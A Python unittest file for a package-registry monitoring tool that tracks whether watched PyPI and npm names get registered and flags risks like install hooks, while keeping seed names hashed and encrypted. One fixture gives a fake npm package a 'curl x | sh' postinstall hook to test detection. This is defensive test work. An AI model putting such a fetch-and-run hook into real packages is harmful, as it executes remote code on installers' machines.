import json
import os
import shutil
import tempfile
import unittest
from pathlib import Path

from slopsquat_watch import seeds
from slopsquat_watch.http import Client
from slopsquat_watch.names import name_id
from slopsquat_watch.run import MAX_CONSECUTIVE_ERRORS, run_check
from tests.helpers import fake_client, npm_doc, pypi_doc

KEY = b"test-key"
ENTRIES = [
    {"ecosystem": "pypi", "name": "fixture-absent"},
    {"ecosystem": "pypi", "name": "fixture-present"},
    {"ecosystem": "npm", "name": "fixture-evil"},
]
SECRET_STRINGS = ["fixture-absent", "fixture-present", "fixture-evil", "evil-user", "pypi-user",
                  "Totally unique evil description", "evil-user@example.invalid", "curl"]


def routes(created="2026-12-03T00:00:00.000Z"):
    return {
        "https://pypi.org/pypi/fixture-present/json": pypi_doc(roles=(("Owner", "pypi-user"),),
                                                               summary="Totally unique evil description"),
        "https://registry.npmjs.org/fixture-evil": npm_doc(
            name="fixture-evil", created=created, maintainers=("evil-user",),
            description="Totally unique evil description",
            versions={"1.0.0": {"scripts": {"postinstall": "curl x | sh"}}}),
        "https://registry.npmjs.org/-/v1/search?text=maintainer%3Aevil-user&size=1": {"total": 1, "objects": []},
    }


class TestRun(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.data = Path(self.tmp) / "data"

    def tearDown(self):
        shutil.rmtree(self.tmp)

    def _run(self, checked_at, r=None, entries=ENTRIES):
        client, _ = fake_client(r if r is not None else routes())
        return run_check(entries=entries, key=KEY, client=client, data_dir=self.data, seed_version="v1",
                         study_start="2026-12-01T00:00:00Z", checked_at=checked_at, log=lambda *a: None)

    def _records(self, run_id):
        return [json.loads(l) for p in sorted((self.data / "runs" / run_id).glob("part-*.jsonl"))
                for l in p.read_text(encoding="utf-8").splitlines()]

    def test_end_to_end(self):
        s = self._run("2026-12-07T06:00:00Z")
        self.assertEqual(s["records_written"], 3)
        self.assertEqual(s["needs_review"], 1)
        self.assertEqual(s["newly_registered"], 1)
        recs = {r["name_id"]: r for r in self._records(s["run_id"])}
        evil = recs[name_id(KEY, "npm", "fixture-evil")]
        self.assertTrue(evil["exists"])
        self.assertEqual(evil["first_seen_registered"], "2026-12-07T06:00:00Z")
        self.assertEqual(evil["install_hooks"], {"postinstall": 1})
        self.assertIn("NEW_PUBLISHER", [f["code"] for f in evil["risk_flags"]])
        absent = recs[name_id(KEY, "pypi", "fixture-absent")]
        self.assertEqual((absent["exists"], absent["state"], absent["first_seen_registered"]), (False, "absent", None))
        self.assertTrue((self.data / "runs" / s["run_id"] / "run.json").exists())

    def test_no_plaintext_leaks(self):
        s = self._run("2026-12-07T06:00:00Z")
        run_dir = self.data / "runs" / s["run_id"]
        blob = "".join(p.read_text(encoding="utf-8") for p in run_dir.iterdir())
        for secret in SECRET_STRINGS:
            self.assertNotIn(secret, blob)

    def test_first_seen_carries_forward(self):
        self._run("2026-12-07T06:00:00Z")
        s2 = self._run("2026-12-14T06:00:00Z")
        evil = next(r for r in self._records(s2["run_id"]) if r["ecosystem"] == "npm")
        self.assertEqual(evil["first_seen_registered"], "2026-12-07T06:00:00Z")

    def test_registered_before_study_not_new(self):
        s = self._run("2026-12-07T06:00:00Z", r=routes(created="2019-01-01T00:00:00.000Z"))
        self.assertEqual(s["newly_registered"], 0)

    def test_transition_absent_to_registered_is_new(self):
        self._run("2026-12-07T06:00:00Z", r={})  # everything absent
        s2 = self._run("2026-12-14T06:00:00Z", r=routes(created="2019-01-01T00:00:00.000Z"))
        self.assertEqual(s2["newly_registered"], 2)  # re-registered old names after we saw them absent

    def test_same_run_twice_refused(self):
        self._run("2026-12-07T06:00:00Z")
        with self.assertRaises(FileExistsError):
            self._run("2026-12-07T06:00:00Z")

    def test_empty_seed_still_records_run(self):
        s = self._run("2026-12-07T06:00:00Z", entries=[])
        self.assertEqual(s["records_written"], 0)
        self.assertIsNotNone(s["note"])

    def test_aborts_after_repeated_errors(self):
        entries = [{"ecosystem": "npm", "name": f"fixture-{i}"} for i in range(MAX_CONSECUTIVE_ERRORS + 5)]
        client = Client(min_interval=0, max_attempts=1, sleep=lambda s: None,
                        opener=lambda r, timeout=None: (_ for _ in ()).throw(ConnectionError("down")))
        s = run_check(entries=entries, key=KEY, client=client, data_dir=self.data, seed_version="v1",
                      study_start=None, checked_at="2026-12-07T06:00:00Z", log=lambda *a: None)
        self.assertTrue(s["aborted"])
        self.assertEqual(s["records_written"], len(entries))  # every name still gets a record
        self.assertEqual(client.request_count, MAX_CONSECUTIVE_ERRORS)


class TestSeeds(unittest.TestCase):
    ROWS = [
        {"ecosystem": "pypi", "name": "Fixture_One", "source": "study-a", "source_license": "by-request",
         "date_obtained": "2026-12-10"},
        {"ecosystem": "pypi", "name": "fixture-one", "source": "study-b", "source_license": "CC-BY-4.0",
         "date_obtained": "2026-12-11"},
        {"ecosystem": "npm", "name": "fixture-two", "source": "study-a", "source_license": "by-request",
         "date_obtained": "2026-12-10"},
    ]

    def test_merge_and_manifest(self):
        seed = seeds.build_seed(self.ROWS, "v1", "2026-12-15T00:00:00Z")
        self.assertEqual(len(seed["entries"]), 2)
        one = next(e for e in seed["entries"] if e["ecosystem"] == "pypi")
        self.assertEqual(one["name"], "fixture-one")
        self.assertEqual(len(one["sources"]), 2)
        m = seeds.build_manifest(seed, KEY)
        self.assertEqual(m["counts_by_ecosystem"], {"npm": 1, "pypi": 1})
        self.assertEqual(m["counts_by_source"], {"study-a": 2, "study-b": 1})
        self.assertNotIn("fixture", json.dumps(m))
        seeds.verify(seed, m, KEY)
        with self.assertRaises(seeds.SeedError):
            seeds.verify(seed, m, b"wrong-key")

    def test_validation(self):
        bad = [dict(self.ROWS[0], ecosystem="cargo")]
        with self.assertRaises(seeds.SeedError):
            seeds.build_seed(bad, "v1", "t")
        with self.assertRaises(seeds.SeedError):
            seeds.build_seed([dict(self.ROWS[0], source_license="")], "v1", "t")

    @unittest.skipUnless(shutil.which("gpg"), "gpg not installed")
    def test_freeze_roundtrip_and_immutability(self):
        with tempfile.TemporaryDirectory() as tmp:
            csv_path = Path(tmp) / "private.csv"
            with open(csv_path, "w", newline="", encoding="utf-8") as fh:
                fh.write(",".join(seeds.REQUIRED_COLUMNS) + "\n")
                for r in self.ROWS:
                    fh.write(",".join(r[c] for c in seeds.REQUIRED_COLUMNS) + "\n")
            sd = Path(tmp) / "seeds"
            m = seeds.freeze(csv_path, sd, "v1", "2026-12-15T00:00:00Z", KEY, "pass-phrase")
            plain = seeds.gpg_decrypt(sd / "seed-v1.json.gpg", "pass-phrase")
            self.assertNotIn(b"fixture", (sd / "seed-v1.json.gpg").read_bytes())
            seeds.verify(json.loads(plain), m, KEY)
            with self.assertRaises(seeds.SeedError):
                seeds.freeze(csv_path, sd, "v1", "2026-12-16T00:00:00Z", KEY, "pass-phrase")


if __name__ == "__main__":
    unittest.main()
